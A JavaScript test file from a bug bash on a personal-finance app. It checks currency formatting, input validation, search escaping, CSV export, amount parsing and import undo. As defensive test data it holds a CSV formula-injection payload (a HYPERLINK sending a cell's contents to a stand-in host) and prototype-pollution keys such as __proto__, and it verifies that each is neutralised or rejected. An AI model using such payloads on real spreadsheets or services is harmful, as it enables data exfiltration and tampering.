// Fixes from a bug bash across the app, each held by the test that found it.
//
// Runs against a freshly seeded demo database in its own temp folder.

import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'finstore-bugbash-'));
process.env.FINSTORE_DB_DIR = dir;
process.env.PLAID_CLIENT_ID = '';
process.env.PLAID_SECRET = '';

const { seedDemo } = await import('../server/demo.js');
const { default: db } = await import('../server/db.js');
const { goalSuggestions } = await import('../server/goals.js');
const { default: express } = await import('express');
const { queryGuard } = await import('../server/validate.js');
const { default: ledgerRoutes } = await import('../server/routes/ledger.js');
const { default: planRoutes } = await import('../server/routes/plan.js');
const { default: insightsRoutes } = await import('../server/routes/insights.js');
const { default: connectionRoutes } = await import('../server/routes/connections.js');
const { toCsv } = await import('../server/export.js');
const { parseAmount, importCsv, undoImport } = await import('../server/importcsv.js');
const { splitTransaction } = await import('../server/ledger.js');
const { createManual } = await import('../server/manual.js');
seedDemo();

const app = express();
app.use(express.json());
app.use('/api', queryGuard);
for (const r of [ledgerRoutes, planRoutes, insightsRoutes, connectionRoutes]) app.use(r);
const server = app.listen(0, '127.0.0.1');
await new Promise((r) => server.once('listening', r));
const base = `http://127.0.0.1:${server.address().port}`;
const get = async (p) => {
  const r = await fetch(base + p);
  return { status: r.status, body: await r.json().catch(() => null) };
};
test.after(() => server.close());

test('goal suggestions state their amounts in the goal\'s currency', () => {
  for (const [currency, sym] of [['CAD', 'C\\$'], ['USD', '\\$']]) {
    const s = goalSuggestions(currency);
    assert.ok(s.length > 0, `${currency}: some suggestion`);
    for (const g of s) {
      // Every figure in the reason and the name carries its symbol: "C$5,936",
      // never a bare "5,936" that reads the same in either currency.
      for (const text of [g.why, g.name]) {
        const bare = text.match(new RegExp(`(?<!${sym}|\\d|,)\\d{1,3}(,\\d{3})+`, 'g'));
        assert.equal(bare, null, `${currency} "${text}" has an amount with no currency`);
      }
    }
  }
  const debt = goalSuggestions('CAD').find((g) => g.kind === 'debt');
  assert.match(debt.why, /^You currently owe C\$\d[\d,]*\.$/);
});

test('a repeated or malformed month or currency is a 400, not a 500', async () => {
  for (const p of [
    '/api/transactions?month=2026-01&month=2026-02',
    '/api/spending?month=a&month=b',
    '/api/flow?month=a&month=b',
    '/api/budgets?month=a&month=b',
    '/api/budgets?currency=USD&currency=CAD',
    '/api/review?month=x',
    '/api/review?month=2026-1',
    '/api/transactions?q[a]=1',
  ]) {
    const r = await get(p);
    assert.equal(r.status, 400, `${p} → ${r.status} ${JSON.stringify(r.body)}`);
  }
  assert.equal((await get('/api/transactions?offset=99999999999999999999')).status, 200);
  assert.equal((await get('/api/export/constructor.csv')).status, 404);
  assert.equal((await get('/api/export/__proto__.csv')).status, 404);
});

test('transaction search matches % and _ as typed, not as wildcards', async () => {
  const all = (await get('/api/transactions?limit=1')).body.total;
  assert.ok(all > 0);
  for (const q of ['_', '%', '%25']) {
    const r = await get(`/api/transactions?limit=1&q=${encodeURIComponent(q)}`);
    assert.equal(r.status, 200);
    assert.ok(r.body.total < all, `q=${q} matched ${r.body.total} of ${all}`);
  }
});

test('an exported cell that starts like a formula is written as text', () => {
  const csv = toCsv([
    { name: '=HYPERLINK("http://x.example/?d="&B2,"Refund")', amount: -12.5, memo: '-12.50', at: '@SUM(1+1)' },
  ]);
  const line = csv.split('\n')[1];
  assert.ok(line.startsWith(`"'=HYPERLINK`), line);
  assert.ok(line.includes(',-12.5,-12.50,'), 'numbers and number-text stay as they are');
  assert.ok(line.endsWith(`'@SUM(1+1)`), line);
});

test('bank amount formats: typeset minus, CR/DR with no space, a currency code before $', () => {
  assert.equal(parseAmount('\u221212.00'), -12);
  assert.equal(parseAmount('12.34CR'), -12.34);
  assert.equal(parseAmount('1500.00DR'), 1500);
  assert.equal(parseAmount('CAD$12.00'), 12);
  assert.equal(parseAmount('E3'), null);
});

test('undoing an import removes its account even after a row was split', () => {
  const r = importCsv({
    text: 'Date,Description,Amount\n2026-03-02,COSTCO,-120.00\n2026-03-03,CAFE,-8.00\n',
    filename: 'side.csv',
    newAccount: { name: 'Side chequing', type: 'depository', subtype: 'checking', currency: 'CAD' },
  });
  const costco = db.prepare(`SELECT id FROM transactions WHERE import_id = ? AND amount = 120`).get(r.importId);
  splitTransaction(costco.id, { parts: [{ amount: 100 }, { amount: 20 }] });
  const undone = undoImport(r.importId);
  assert.equal(undone.accountRemoved, true, undone.keptBecause);
  assert.equal(db.prepare('SELECT COUNT(*) AS n FROM accounts WHERE id = ?').get(r.accountId).n, 0);
});

test('a manual account needs a real kind and a real currency', () => {
  assert.throws(() => createManual({ name: 'x', kind: 'constructor', value: 1 }), { status: 400 });
  assert.throws(() => createManual({ name: 'x', kind: '__proto__', value: 1 }), { status: 400 });
  assert.throws(() => createManual({ name: 'Gold', kind: 'other_asset', currency: 'xau dollars', value: 1 }), { status: 400 });
});
